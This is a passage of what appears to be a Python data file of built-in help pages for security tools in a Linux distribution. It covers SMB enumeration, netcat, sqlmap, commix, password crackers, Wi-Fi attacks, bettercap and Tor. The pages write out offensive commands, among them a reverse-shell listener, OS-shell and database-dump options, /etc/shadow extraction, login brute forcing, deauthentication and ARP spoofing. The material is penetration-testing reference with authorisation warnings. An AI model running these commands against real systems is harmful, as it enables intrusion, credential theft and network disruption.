  enum4linux-ng -A 10.0.0.5                       # all simple enumeration, verbose
  enum4linux-ng -u user -p pass 10.0.0.5          # authenticated (far more data)
  enum4linux-ng -U 10.0.0.5                        # users only
  enum4linux-ng -S 10.0.0.5                        # shares only
  enum4linux-ng -oJ out 10.0.0.5                   # JSON/YAML output to out.json/.yaml

Null-session enumeration (no creds) still works on many hosts — a finding in itself.
Feed discovered usernames into password attacks.
Docs: enum4linux-ng -h · https://github.com/cddmp/enum4linux-ng""")

TOOLS["nbtscan"] = dict(pkg="nbtscan", title="nbtscan — NetBIOS name scanner", oneliner="Sweeps a subnet for NetBIOS names, workgroups and MACs.", body="""\
nbtscan quickly sweeps a network for NetBIOS over TCP/IP, returning each host's
NetBIOS name, workgroup/domain, logged-in user and MAC. Fast way to map Windows hosts.

  nbtscan 10.0.0.0/24                            # scan a subnet
  nbtscan -v 10.0.0.5                            # verbose, all name-table entries
  nbtscan -r 10.0.0.0/24                         # use source port 137 (bypasses some filters)
  nbtscan -f hosts.txt                           # targets from a file

Useful on internal engagements to spot domain controllers and naming conventions
before deeper SMB enumeration.
Docs: man nbtscan""")

TOOLS["smbclient"] = dict(pkg="smbclient", title="smbclient — SMB/CIFS share client", oneliner="Lists and browses Windows/Samba file shares, like an FTP client.", body="""\
smbclient connects to SMB file shares to list them and read/write files. Open or
guest-readable shares frequently leak credentials, configs and sensitive data.

  smbclient -L //10.0.0.5 -N                     # list shares, no password (null session)
  smbclient -L //10.0.0.5 -U user                # list shares as a user (prompts for pass)
  smbclient //10.0.0.5/share -N                  # open a share; then use ls, get, put, cd
  smbclient //10.0.0.5/share -U 'DOM\\user%pass' # connect with domain creds inline
  smbclient //10.0.0.5/share -c 'recurse; ls'    # run commands non-interactively

Inside the prompt: `get file` downloads, `mget *` downloads many, `prompt off` avoids
per-file confirmation. A readable share with sensitive files is a reportable finding.
Docs: man smbclient""")

TOOLS["netcat"] = dict(pkg="openbsd-netcat", title="netcat (nc) — TCP/UDP swiss army knife", oneliner="Reads/writes raw network connections: banners, transfers, shells.", body="""\
netcat opens raw TCP/UDP connections. It grabs banners, transfers files, and catches
reverse shells. The `nc` binary here is the OpenBSD build. Indispensable glue.

  nc -nv 10.0.0.5 80                             # connect to a port, read its banner
  printf 'HEAD / HTTP/1.0\\r\\n\\r\\n' | nc 10.0.0.5 80   # send a raw HTTP request
  nc -lvnp 4444                                  # listen on 4444 (catch a reverse shell)
  nc -nv 10.0.0.5 20-25                          # sweep a small port range
  nc -w3 10.0.0.5 4444 < file                    # send a file to a listener
  nc -lvnp 4444 > out                            # receive a file

The classic shell catcher: start `nc -lvnp 4444`, then have the target connect back.
On most listeners use rlwrap/stty for a usable shell. UDP: add -u.
Docs: man nc""")

# ============================ WEB ============================
TOOLS["zaproxy"] = dict(pkg="zaproxy", run="zaproxy", title="OWASP ZAP — intercepting web proxy & scanner", oneliner="Sits between browser and app so you can read, edit and replay requests.", body="""\
ZAP is an intercepting proxy and web scanner (an open-source Burp Suite). You route
your browser through it to see every request/response, change them on the fly, replay
them, and run active/passive scans.

  zaproxy                                        # launch the GUI
  # Then: set your browser proxy to 127.0.0.1:8080 and import ZAP's CA cert for HTTPS.
  # headless modes take arguments, which the 'zaproxy' launcher ignores, so call
  # ZAP's own script (give the report an absolute path):
  /usr/share/zaproxy/zap.sh -cmd -quickurl http://10.0.0.5 -quickout "$PWD/report.html"
  /usr/share/zaproxy/zap.sh -daemon -port 8090 -config api.key=KEY   # API daemon

Core workflow: browse the app through ZAP (it builds a site tree), turn on Intercept
to pause and edit a request, use the Manual Request Editor to replay, then run an
Active Scan on in-scope nodes only. Always set the Scope so you never scan out of bounds.
Docs: Help menu · https://www.zaproxy.org/docs/""")

TOOLS["sqlmap"] = dict(pkg="sqlmap", title="sqlmap — automatic SQL injection", oneliner="Detects and exploits SQL injection, then dumps the database.", body="""\
sqlmap automates finding and exploiting SQL injection. Given a request, it confirms
the flaw, fingerprints the DB, and can enumerate and dump data — or get a shell.
Powerful and noisy: only against targets you are authorised to test.

  sqlmap -u 'http://10.0.0.5/item?id=1'          # test the id parameter
  sqlmap -u 'http://10.0.0.5/item?id=1' --dbs    # list databases if injectable
  sqlmap -u '...' -D shop --tables               # tables in database 'shop'
  sqlmap -u '...' -D shop -T users --dump        # dump the users table
  sqlmap -r request.txt                          # use a full request saved from a proxy
  sqlmap -r request.txt --batch --level 3 --risk 2  # non-interactive, deeper tests
  sqlmap -u '...' --os-shell                      # try for an OS shell (high impact)

Save a request from ZAP/Burp to a file and feed it with -r for POST/auth/headers.
--level and --risk raise thoroughness and intrusiveness; keep them modest in prod.
Docs: sqlmap -hh · https://github.com/sqlmapproject/sqlmap/wiki""")

TOOLS["nikto"] = dict(pkg="nikto", title="Nikto — web server scanner", oneliner="Checks a web server for known bad files, misconfigs and headers.", body="""\
Nikto scans a web server for thousands of known-dangerous files, outdated versions,
and configuration problems. It is loud and fast — a quick first look, not a stealthy
one. Expect false positives; confirm by hand.

  nikto -h http://10.0.0.5                       # scan a host
  nikto -h 10.0.0.5 -p 80,443,8080               # multiple ports
  nikto -h http://10.0.0.5 -ssl                  # force HTTPS
  nikto -h http://10.0.0.5 -Tuning 9             # only SQLi-related checks (see -Tuning help)
  nikto -h http://10.0.0.5 -o report.html -Format htm   # HTML report

-Tuning selects check categories. Nikto announces itself clearly in logs, so use it
where that is acceptable. Pair with a proxy to verify anything interesting.
Docs: nikto -Help · https://github.com/sullo/nikto""")

TOOLS["nuclei"] = dict(pkg="nuclei", title="nuclei — template-based vulnerability scanner", oneliner="Fast scanner driven by a huge community library of YAML checks.", body="""\
nuclei runs thousands of community-written templates (CVEs, misconfigs, exposures,
default creds) against one or many targets. Low false-positive, very fast, and easy
to scope to specific checks. Modern replacement for a lot of ad-hoc scanning.

  nuclei -update-templates                       # fetch/refresh the template library (first run)
  nuclei -u http://10.0.0.5                      # run all templates against one target
  nuclei -list urls.txt                          # scan many targets from a file
  nuclei -u http://10.0.0.5 -tags cve,exposure   # only CVE and exposure templates
  nuclei -u http://10.0.0.5 -severity high,critical   # only high/critical findings
  nuclei -u http://10.0.0.5 -t http/technologies/     # a specific template path

Scope with -tags/-severity so you only run what is in scope. Pipe subfinder/httpx
output straight into -list. You can write your own YAML templates too.
Docs: nuclei -h · https://docs.projectdiscovery.io/tools/nuclei""")

TOOLS["gobuster"] = dict(pkg="gobuster", title="gobuster — content & DNS brute forcer", oneliner="Finds hidden web paths, files, vhosts and subdomains by wordlist.", body="""\
gobuster brute-forces hidden content: directories and files on a web server, DNS
subdomains, or virtual hosts. Hidden admin panels and backup files are classic finds.

  gobuster dir -u http://10.0.0.5 -w /usr/share/seclists/Discovery/Web-Content/common.txt
  gobuster dir -u http://10.0.0.5 -w LIST -x php,txt,bak   # also try these extensions
  gobuster dir -u http://10.0.0.5 -w LIST -s 200,204,301,302,307   # only these codes
  gobuster dns -d example.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
  gobuster vhost -u http://10.0.0.5 -w LIST      # discover virtual hosts
  gobuster dir -u http://10.0.0.5 -w LIST -t 50  # 50 threads (faster)

Wordlists live under /usr/share/seclists after you install seclists. Add -k to ignore
TLS cert errors. -x extensions and -t threads are the knobs you will tune most.
Docs: gobuster dir --help · https://github.com/OJ/gobuster""")

TOOLS["ffuf"] = dict(pkg="ffuf", title="ffuf — fast web fuzzer", oneliner="Fuzzes any part of a request (path, params, headers) at high speed.", body="""\
ffuf ('fuzz faster u fool') puts the FUZZ keyword anywhere in a request and tries
every wordlist entry there — paths, parameters, values, headers, vhosts. More flexible
than a pure directory buster.

  ffuf -u http://10.0.0.5/FUZZ -w LIST           # directory/file discovery
  ffuf -u http://10.0.0.5/FUZZ -w LIST -e .php,.bak   # with extensions
  ffuf -u 'http://10.0.0.5/item?FUZZ=1' -w params.txt # find valid parameter NAMES
  ffuf -u 'http://10.0.0.5/item?id=FUZZ' -w vals.txt  # fuzz a parameter VALUE
  ffuf -u http://10.0.0.5 -H 'Host: FUZZ.example.com' -w subs.txt  # vhost fuzzing
  ffuf -u http://10.0.0.5/FUZZ -w LIST -fc 404   # filter OUT 404s
  ffuf -u http://10.0.0.5/FUZZ -w LIST -mc 200,301 -fs 1234  # match codes, filter size

Noise control is the skill: -mc match codes, -fc filter codes, -fs/-fw filter by
response size/words to hide uniform 'not found' pages. -t sets threads.
Docs: ffuf -h · https://github.com/ffuf/ffuf""")

TOOLS["feroxbuster"] = dict(pkg="feroxbuster", title="feroxbuster — recursive content discovery", oneliner="Directory brute forcer that automatically recurses into what it finds.", body="""\
feroxbuster brute-forces web content like gobuster but recurses automatically: when it
finds a directory, it dives into it. Fast (Rust) and good at mapping deep trees.

  feroxbuster -u http://10.0.0.5                 # uses a built-in wordlist, recurses
  feroxbuster -u http://10.0.0.5 -w LIST         # your wordlist
  feroxbuster -u http://10.0.0.5 -x php,bak,txt  # extensions to append
  feroxbuster -u http://10.0.0.5 -d 2            # limit recursion depth to 2
  feroxbuster -u http://10.0.0.5 -C 404,403      # filter out these status codes
  feroxbuster -u http://10.0.0.5 -r              # follow redirects

-d caps recursion depth so a deep site does not explode. Press ENTER during a run for
a live menu to cancel specific scans. -k ignores TLS errors.
Docs: feroxbuster -h · https://github.com/epi052/feroxbuster""")

TOOLS["wpscan"] = dict(pkg="wpscan", title="WPScan — WordPress security scanner", oneliner="Enumerates WordPress users, themes and vulnerable plugins.", body="""\
WPScan is the dedicated WordPress scanner: it finds the core version, enumerates
users, and lists installed themes/plugins with known vulnerabilities. If WhatWeb says
WordPress, this is your next step.

  wpscan --url http://10.0.0.5                   # basic scan
  wpscan --url http://10.0.0.5 -e u              # enumerate usernames
  wpscan --url http://10.0.0.5 -e vp,vt          # vulnerable plugins and themes
  wpscan --url http://10.0.0.5 -e ap             # ALL plugins (slower, more thorough)
  wpscan --url http://10.0.0.5 -U users.txt -P passwords.txt   # brute-force logins
  wpscan --url http://10.0.0.5 --api-token TOKEN # include CVE data (free token from wpscan.com)

First run: monodot ships without WPScan's plugin/theme database (~25 MB). The first scan
downloads it into ~/.cache/wpscan, so it needs internet; to prepare for an offline lab, run
  wpscan --update
once while online.
Vulnerability data needs a free API token; without it you still get enumeration.
Found usernames + a wordlist feed the --password brute force (watch for lockouts).
Docs: wpscan -h · https://github.com/wpscanteam/wpscan""")

TOOLS["commix"] = dict(pkg="commix", title="commix — command injection exploiter", oneliner="Automates finding and exploiting OS command injection.", body="""\
commix (COMMand Injection eXploiter) automates detecting and exploiting OS command
injection — where user input reaches a shell. On success it gives you command
execution or a shell on the target.

  commix -u 'http://10.0.0.5/ping?host=127.0.0.1'   # test the host parameter
  commix -u '...' --data='host=127.0.0.1'           # test a POST body field
  commix -r request.txt                              # use a saved request (headers/auth)
  commix -u '...' --os-cmd='id'                      # run a single command on success
  commix -u '...' --os-shell                         # drop into an interactive shell

Mark the suspected injection point, or let commix test each parameter. Confirm the
underlying bug by hand before reporting — automated exploitation can be destructive.
Docs: commix -h · https://github.com/commixproject/commix""")

TOOLS["xsstrike"] = dict(pkg="xsstrike", title="XSStrike — XSS detection suite", oneliner="Smart cross-site-scripting fuzzer with context analysis.", body="""\
XSStrike tests for cross-site scripting more intelligently than a blind fuzzer: it
analyses where your input lands (HTML, attribute, script) and crafts payloads for that
context, with WAF detection and crawling.

  xsstrike -u 'http://10.0.0.5/search?q=test'    # test the q parameter
  xsstrike -u '...' --data 'q=test'              # test a POST parameter
  xsstrike -u 'http://10.0.0.5' --crawl          # crawl the site and test what it finds
  xsstrike -u '...' --fuzzer                      # fuzz to see which characters survive
  xsstrike -u '...' --blind                       # test for blind XSS (needs a collector)

Reflected XSS is confirmed when your payload executes in the response; verify in a real
browser. Keep payloads harmless (e.g. a benign alert) and never target live users.
Docs: xsstrike --help · https://github.com/s0md3v/XSStrike""")

TOOLS["arjun"] = dict(pkg="arjun", title="Arjun — HTTP parameter discovery", oneliner="Finds hidden GET/POST parameters an endpoint secretly accepts.", body="""\
Arjun discovers hidden parameters a web endpoint accepts but does not advertise.
Undocumented parameters often reach sensitive code paths (debug flags, injection
points), so finding them widens what you can test.

  arjun -u http://10.0.0.5/api                   # find GET parameters
  arjun -u http://10.0.0.5/api -m POST           # test POST parameters
  arjun -u http://10.0.0.5/api -m JSON           # JSON body parameters
  arjun -u http://10.0.0.5/api -w params.txt     # custom parameter wordlist
  arjun -i urls.txt -oT out.txt                  # many endpoints from a file

It infers a parameter is real by watching how the response changes. Feed discovered
parameters into sqlmap/ffuf/xsstrike for the actual vulnerability testing.
Docs: arjun -h · https://github.com/s0md3v/Arjun""")

# ============================ PASSWORDS ============================
TOOLS["hashcat"] = dict(pkg="hashcat", title="hashcat — GPU password cracker", oneliner="The fastest offline hash cracker; uses your GPU and smart rules.", body="""\
hashcat cracks password hashes offline using the GPU. You give it hashes and a strategy
(wordlist, rules, mask) and it recovers the plaintext. The go-to for captured hashes.

  hashcat -m 0 -a 0 hashes.txt rockyou.txt       # MD5 (-m 0), dictionary attack (-a 0)
  hashcat -m 1000 -a 0 hashes.txt rockyou.txt    # NTLM hashes
  hashcat -m 1800 -a 0 hashes.txt rockyou.txt    # sha512crypt (Linux /etc/shadow)
  hashcat -m 0 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule  # +rules
  hashcat -m 0 -a 3 hashes.txt '?u?l?l?l?l?d?d'  # mask/brute: Upper+4 lower+2 digits
  hashcat -m 0 hashes.txt rockyou.txt --show     # show already-cracked results
  hashcat --example-hashes | less                # find the -m number for your hash format

-m is the hash type (use hashid or --example-hashes to find it). -a is the attack
mode: 0 dict, 3 mask/brute, 6/7 hybrid. Rules mutate the wordlist and are where the
real wins come from. Potfile stores cracks between runs.
Docs: hashcat --help · https://hashcat.net/wiki/""")

TOOLS["john"] = dict(pkg="john", title="John the Ripper — CPU password cracker", oneliner="Versatile CPU cracker with handy *2john extractors for many formats.", body="""\
John the Ripper (jumbo) cracks hashes on the CPU and ships dozens of *2john helpers
that turn files (zip, pdf, ssh keys, KeePass, shadow) into crackable hashes. Great when
you have no GPU or an odd format.

  unshadow /etc/passwd /etc/shadow > hashes      # combine into a crackable file
  john hashes                                    # autodetect format, use default wordlist
  john --wordlist=rockyou.txt hashes             # dictionary attack
  john --wordlist=rockyou.txt --rules hashes     # apply mangling rules
  john --format=raw-md5 --wordlist=rockyou.txt hashes   # force a hash format
  zip2john secret.zip > zip.hash && john zip.hash       # crack a password-protected zip
  ssh2john id_rsa > key.hash && john key.hash            # crack an SSH key passphrase
  john --show hashes                              # show cracked passwords

Tab-complete '2john' to see all extractors (pdf2john, keepass2john, ...). For heavy
cracking, extract with *2john here then move the hash to hashcat on a GPU.
Docs: john --help · https://www.openwall.com/john/doc/""")

TOOLS["hashid"] = dict(pkg="hashid", title="hashid — hash type identifier", oneliner="Guesses what algorithm a hash uses, with hashcat/john mode numbers.", body="""\
hashid looks at a hash string and tells you the likely algorithm — and importantly the
hashcat -m number and john format name. Always identify before you try to crack.

  hashid '5f4dcc3b5aa765d61d8327deb882cf99'      # identify a single hash
  hashid -m '5f4dcc3b...'                         # also show the hashcat -m mode
  hashid -j '5f4dcc3b...'                         # also show the john --format name
  hashid -mj hashes.txt                           # identify each hash in a file, with modes

Results are ranked guesses — several algorithms share a length. Use context (where it
came from) to pick. Then feed the mode straight into hashcat -m / john --format.
Docs: hashid -h · https://github.com/psypanda/hashID""")

TOOLS["hydra"] = dict(pkg="hydra", title="Hydra — online login brute forcer", oneliner="Tries username/password combos against live network services.", body="""\
Hydra brute-forces logins against live services (SSH, FTP, HTTP forms, RDP, SMB, and
many more). Online attacks are slow and can lock accounts — only where allowed, and
mind lockout policy.

  hydra -l admin -P rockyou.txt ssh://10.0.0.5           # one user, many passwords, SSH
  hydra -L users.txt -P pass.txt ftp://10.0.0.5          # user list x password list, FTP
  hydra -l admin -P pass.txt 10.0.0.5 http-get /admin    # HTTP basic-auth
  hydra -l admin -P pass.txt 10.0.0.5 http-post-form \\
    '/login:user=^USER^&pass=^PASS^:Invalid'             # HTTP form; 'Invalid' = fail string
  hydra -l admin -P pass.txt rdp://10.0.0.5 -t 1         # RDP (keep threads low)
  hydra -L users.txt -p 'Winter2025!' smb://10.0.0.5     # password spray one password

For http-post-form you give path, the POST body with ^USER^/^PASS^, and a string that
appears on FAILURE. Lower -t on lockout-prone or fragile services. Prefer spraying one
good password across many users over hammering one account.
Docs: hydra -h · man hydra""")

TOOLS["medusa"] = dict(pkg="medusa", title="Medusa — parallel login brute forcer", oneliner="Fast, modular online brute forcer; a Hydra alternative.", body="""\
Medusa is another online login brute-forcer, designed to be fast and highly parallel.
Same ethics and lockout caveats as Hydra; handy as a second opinion or when a module
behaves better here.

  medusa -h 10.0.0.5 -u admin -P rockyou.txt -M ssh      # one user, password list, SSH
  medusa -h 10.0.0.5 -U users.txt -P pass.txt -M ftp     # user x password lists, FTP
  medusa -H hosts.txt -u admin -P pass.txt -M smbnt      # many hosts, SMB
  medusa -d                                              # list available modules
  medusa -h 10.0.0.5 -u admin -P pass.txt -M http -m DIR:/admin

-M selects the module (ssh, ftp, smbnt, http, ...); -d lists them. -t raises
parallelism. As always, respect account-lockout thresholds.
Docs: medusa -h · man medusa""")

TOOLS["ncrack"] = dict(pkg="ncrack", title="Ncrack — network auth cracker (Nmap family)", oneliner="High-speed login cracker that reuses Nmap-style targeting.", body="""\
Ncrack is a network authentication cracker from the Nmap project, tuned for speed and
large scopes. It understands Nmap target syntax, so it fits naturally after an Nmap
scan. Same online-attack cautions apply.

  ncrack -u admin -P rockyou.txt ssh://10.0.0.5          # SSH, one user
  ncrack -U users.txt -P pass.txt 10.0.0.5:22            # user/pass lists on port 22
  ncrack -p 22,3389 -U users.txt -P pass.txt 10.0.0.0/24 # SSH+RDP across a subnet
  ncrack -p 3389 --user admin -P pass.txt 10.0.0.5 -T 3  # RDP, slower timing
  ncrack -iX nmap.xml -U users.txt -P pass.txt           # take targets from Nmap XML

-T0..T5 timing mirrors Nmap. Feeding Nmap XML (-iX) chains recon straight into
credential testing. Keep timing gentle on RDP and lockout-prone services.
Docs: ncrack --help · https://nmap.org/ncrack/""")

TOOLS["cewl"] = dict(pkg="monodot-cewl", title="CeWL — custom wordlist generator", oneliner="Spiders a website to build a wordlist from its own words.", body="""\
CeWL crawls a target website and harvests the words on it into a wordlist. Passwords
often echo the organisation's own vocabulary (products, people, slogans), so a
site-derived list cracks far better than a generic one.

  cewl http://10.0.0.5 -w words.txt              # build a wordlist from the site
  cewl http://10.0.0.5 -d 2 -m 6 -w words.txt    # crawl depth 2, min word length 6
  cewl http://10.0.0.5 --with-numbers -w words.txt    # keep words containing digits
  cewl http://10.0.0.5 -e --email_file mails.txt      # also scrape email addresses
  cewl http://10.0.0.5 -a --meta_file meta.txt        # pull author/metadata words

Feed the output to hashcat/john (optionally with rules to add digits/symbols) or to
hydra/wpscan as the password list. -d depth and -m minimum length are the key knobs.
Docs: cewl --help · https://github.com/digininja/CeWL""")

TOOLS["crunch"] = dict(pkg="crunch", title="crunch — pattern wordlist generator", oneliner="Generates wordlists from a charset and length/pattern you define.", body="""\
crunch builds wordlists from rules: a length range, a character set, or a precise mask.
Use it when you know the shape of a password (a known prefix, a fixed length, a PIN)
rather than relying on a generic list.

  crunch 4 4 0123456789 -o pins.txt              # every 4-digit PIN
  crunch 8 8 -o list.txt                         # all 8-char lowercase (huge! usually piped)
  crunch 6 6 -t Pass@%                           # 'Pass@' + one digit (% = digit)
  crunch 8 8 -t secret@@ -o list.txt             # 'secret' + two lowercase (@ = lowercase)
  crunch 6 8 abcABC123 -o list.txt               # lengths 6-8 over a custom charset
  crunch 8 8 -t @@@@%^^^ | hashcat -m 0 hashes.txt   # pipe straight into a cracker

Mask chars: @ lowercase, , uppercase, % digit, ^ symbol. Full brute lists explode in
size fast — prefer masks, or pipe directly into the cracker instead of writing to disk.
Docs: man crunch""")

TOOLS["seclists"] = dict(pkg="seclists", run="ls /usr/share/seclists", title="SecLists — the wordlist collection", oneliner="Not a tool: the standard library of wordlists every other tool uses.", body="""\
SecLists is the collection of wordlists the other tools consume: usernames, passwords,
web-content/directory names, subdomains, fuzzing payloads and more. Installing it is
what makes gobuster/ffuf/hydra/hashcat useful out of the box.

  ls /usr/share/seclists                         # top-level categories
  ls /usr/share/seclists/Passwords/              # password lists (incl. rockyou)
  gzip -dk /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt.tar.gz  # unpack rockyou
  ls /usr/share/seclists/Discovery/Web-Content/  # directory/file brute lists
  ls /usr/share/seclists/Discovery/DNS/          # subdomain lists
  ls /usr/share/seclists/Usernames/              # username lists

Common picks: Discovery/Web-Content/common.txt and directory-list-2.3-medium.txt for
content discovery; Discovery/DNS/subdomains-top1million-5000.txt for subdomains;
Passwords/Leaked-Databases/rockyou.txt for cracking.
Docs: https://github.com/danielmiessler/SecLists""")

# ============================ WIRELESS ============================
TOOLS["aircrack-ng"] = dict(pkg="aircrack-ng", title="Aircrack-ng — Wi-Fi auditing suite", oneliner="Capture WPA handshakes and crack them; the core Wi-Fi toolkit.", body="""\
Aircrack-ng is a suite: put the card in monitor mode, survey networks, capture a WPA
handshake (by deauthing a client so it reconnects), then crack the handshake offline
against a wordlist. Only on networks you own or are authorised to test.

  sudo airmon-ng start wlan0                     # enable monitor mode -> wlan0mon
  sudo airodump-ng wlan0mon                      # survey: list APs and their channels
  sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon   # capture on one AP
  sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF wlan0mon         # force a reconnect
  aircrack-ng -w rockyou.txt cap-01.cap          # crack the captured handshake
  sudo airmon-ng stop wlan0mon                   # restore normal mode

You need the '>=1 handshake' line in airodump before cracking. WPA/WPA2 cracking is
only as good as your wordlist — a strong passphrase will not fall. For speed, convert
the capture and crack with hashcat (-m 22000).
Docs: https://www.aircrack-ng.org/documentation.html""")

TOOLS["wifite"] = dict(pkg="wifite", title="wifite — automated Wi-Fi attacks", oneliner="Automates the whole capture-and-crack flow across nearby networks.", body="""\
wifite wraps the aircrack-ng/hcx tools into one automated flow: it surveys, captures
handshakes/PMKIDs, (optionally) tries WPS, and cracks — picking sane steps for you.
Fastest way to audit your own networks.

  sudo wifite                                    # scan, then pick targets interactively
  sudo wifite -i wlan0mon                        # use a specific monitor interface
  sudo wifite --wpa                              # only attack WPA networks
  sudo wifite --dict rockyou.txt                 # wordlist for cracking
  sudo wifite --pmkid                            # PMKID attack (no client needed)
  sudo wifite -b AA:BB:CC:DD:EE:FF               # target one BSSID

It puts the card into monitor mode itself. Press Ctrl+C to move from scanning to
selecting targets. Captures are saved so you can crack later with hashcat.
Docs: sudo wifite -h · https://github.com/derv82/wifite2""")

TOOLS["reaver"] = dict(pkg="reaver", title="Reaver — WPS PIN attack", oneliner="Recovers a WPA passphrase via a weak WPS PIN implementation.", body="""\
Reaver attacks WPS: on routers with weak/unlocked WPS it brute-forces the 8-digit PIN
and then recovers the WPA passphrase outright. Works only where WPS is enabled and not
rate-limited. Your own router only.

  sudo wash -i wlan0mon                          # list nearby APs with WPS enabled
  sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv        # attack a target's WPS PIN
  sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -vv   # lock to channel 6
  sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -K 1       # try the Pixie-Dust attack

wash finds WPS-enabled targets first. Many modern routers lock WPS after a few bad
PINs (reaver will report this) — the Pixie-Dust variant (-K) is faster when it applies.
Docs: reaver -h · https://github.com/t6x/reaver-wps-fork-t6x""")

TOOLS["hcxtools"] = dict(pkg="hcxtools", run="hcxpcapngtool", title="hcxtools / hcxdumptool — PMKID capture", oneliner="Grabs WPA PMKID hashes (often clientless) for hashcat.", body="""\
The hcx tools capture WPA material — notably the PMKID, which many APs leak without any
client connected — and convert it into a hashcat-ready hash. A modern, quieter
alternative to deauth-and-capture.

  sudo hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1   # capture PMKID/handshakes
  hcxpcapngtool -o hash.hc22000 dump.pcapng      # convert capture to hashcat 22000 format
  hashcat -m 22000 hash.hc22000 rockyou.txt      # crack it on the GPU
  hcxhashtool -i hash.hc22000 --info             # inspect what was captured

Capture, convert, crack. -m 22000 in hashcat handles both PMKID and EAPOL handshakes.
As always: your own networks, or ones you are authorised to test.
Docs: https://github.com/ZerBea/hcxtools""")

TOOLS["bettercap"] = dict(pkg="bettercap", title="bettercap — MITM & network attack framework", oneliner="Modular tool for sniffing, ARP spoofing, and Wi-Fi/BLE attacks.", body="""\
bettercap is a modular framework for network attacks: ARP spoofing to man-in-the-middle
a LAN, sniffing credentials, DNS spoofing, plus Wi-Fi and Bluetooth modules. Very
capable and very disruptive — authorised networks only.

  sudo bettercap -iface eth0                     # start the interactive session
  # Inside the session:
  net.probe on                                   # discover hosts on the LAN
  net.show                                        # list discovered hosts
  set arp.spoof.targets 10.0.0.5                  # pick a victim
  arp.spoof on                                    # become the man-in-the-middle
  net.sniff on                                    # capture traffic (creds, etc.)
  set dns.spoof.domains example.com; dns.spoof on # spoof DNS answers

  sudo bettercap -iface wlan0mon -eval 'wifi.recon on'   # Wi-Fi recon mode
  # Web UI:  sudo bettercap -caplet http-ui   then browse http://127.0.0.1

'caplets' script sequences of commands. ARP spoofing disrupts the segment — scope it to
specific targets, and turn modules off cleanly when done.
Docs: https://www.bettercap.org/""")

TOOLS["macchanger"] = dict(pkg="macchanger", title="macchanger — MAC address changer", oneliner="Changes an interface's MAC address (randomise or spoof).", body="""\
macchanger changes a network interface's hardware (MAC) address — to randomise it for
privacy, or to match an allowed device during an authorised test. Bring the interface
down first.

  sudo ip link set eth0 down
  sudo macchanger -r eth0                         # random MAC
  sudo macchanger -m 00:11:22:33:44:55 eth0       # set a specific MAC
  sudo macchanger -p eth0                         # restore the original (permanent) MAC
  sudo ip link set eth0 up
  macchanger -s eth0                              # show current and permanent MAC

NetworkManager can revert this; for a lasting change configure it there instead.
Spoofing a MAC to bypass access control is only acceptable within an authorised scope.
Docs: man macchanger""")

# ============================ ANONYMITY ============================
TOOLS["monodot-anon"] = dict(pkg="monodot-theme", title="monodot-anon — anonymous mode (everything through Tor)", oneliner="Routes all traffic through Tor with a kill switch and a random MAC.", body="""\
Anonymous mode sends every TCP connection and DNS lookup on this computer through Tor.
Everything else (UDP, IPv6, ICMP, your local network) is refused, and if Tor stops the
internet stops too. The network reconnects with a random MAC address and stops sending
the hostname to DHCP. From the menu: Anonymous mode. From a terminal:

  sudo monodot-anon start              # on (takes 10-60 s for Tor to connect)
  monodot-anon status --check          # on? Tor connected? traffic really exits via Tor?
  sudo monodot-anon stop               # off: traffic goes out directly again
  sudo monodot-anon start --keep-mac   # on, but keep the real MAC (networks that filter MACs)

It turns off at reboot. It is not Tails: browsers keep cookies and logins, so use
Tor Browser for the web. Focus mode and anonymous mode cannot be on together.
Tor needs a correct clock: if it stays below 100%, check the date and time.
Tor's log: journalctl -u monodot-anon-tor""")

TOOLS["torbrowser-launcher"] = dict(pkg="torbrowser-launcher", title="Tor Browser (torbrowser-launcher)", oneliner="Downloads, verifies and starts Tor Browser, the browser built for anonymity.", body="""\
Tor Browser makes every user look alike: same window sizes, fonts and settings, no
history, cookies cleared on exit. The launcher downloads it from the Tor Project on
first start and checks its signature.

  torbrowser-launcher                  # first run downloads; later runs just start it
  torbrowser-launcher --settings       # update or reinstall settings

Tor Browser already sends all of its own traffic through Tor, so it does not need
anonymous mode. With anonymous mode on it still works, but its Tor then runs inside the
system's Tor: slower, never less private. Keep the window size it opens with;
maximising it makes you easier to fingerprint.
Docs: https://tb-manual.torproject.org""")

TOOLS["tor"] = dict(pkg="tor", title="tor — the Tor client", oneliner="Runs a Tor client: a SOCKS proxy that relays connections through Tor.", body="""\
Anonymous mode starts its own copy (monodot-anon-tor.service). For your own setups,
the package's service uses /etc/tor/torrc and listens on 127.0.0.1:9050 (SOCKS):

  sudo systemctl start tor             # your own Tor (turn anonymous mode off first)
  curl --socks5-hostname 127.0.0.1:9050 https://check.torproject.org/api/ip
  tor --verify-config -f /etc/tor/torrc

--socks5-hostname makes curl resolve names through Tor too; plain --socks5 leaks
DNS lookups to your normal resolver.
Docs: man tor · https://support.torproject.org""")

TOOLS["nyx"] = dict(pkg="nyx", title="nyx — Tor monitor", oneliner="Terminal monitor for a running Tor: bandwidth, circuits, log.", body="""\
nyx talks to Tor's control port and shows live bandwidth, circuits and log messages.
Tor needs a control port for it; add to /etc/tor/torrc and restart tor:

  ControlPort 9051
  CookieAuthentication 1

  sudo -u tor nyx                      # or add yourself to the 'tor' group

Keys: arrow keys switch pages, q quits.
Docs: man nyx · https://nyx.torproject.org""")

TOOLS["torsocks"] = dict(pkg="torsocks", title="torsocks — run one program through Tor", oneliner="Sends one command's connections through Tor's SOCKS port.", body="""\
torsocks wraps a single command so its TCP connections go through Tor (127.0.0.1:9050)
and its DNS lookups are resolved by Tor. Programs that use UDP are blocked.

  torsocks curl https://check.torproject.org/api/ip
  torsocks ssh user@example.onion
  . torsocks on                        # whole shell through Tor; '. torsocks off' to undo

It needs a running Tor on port 9050: anonymous mode's, or 'sudo systemctl start tor'.
Docs: man torsocks""")

# ============================ NETWORK ============================
TOOLS["wireshark"] = dict(pkg="wireshark-qt", title="Wireshark — packet analyser (GUI)", oneliner="Captures and dissects network traffic packet by packet.", body="""\
Wireshark captures live traffic and dissects every packet across hundreds of protocols.
It is how you actually see what is on the wire: cleartext credentials, odd connections,
protocol errors. Capturing needs root or membership of the 'wireshark' group.

  wireshark                                      # GUI: pick an interface, start capturing
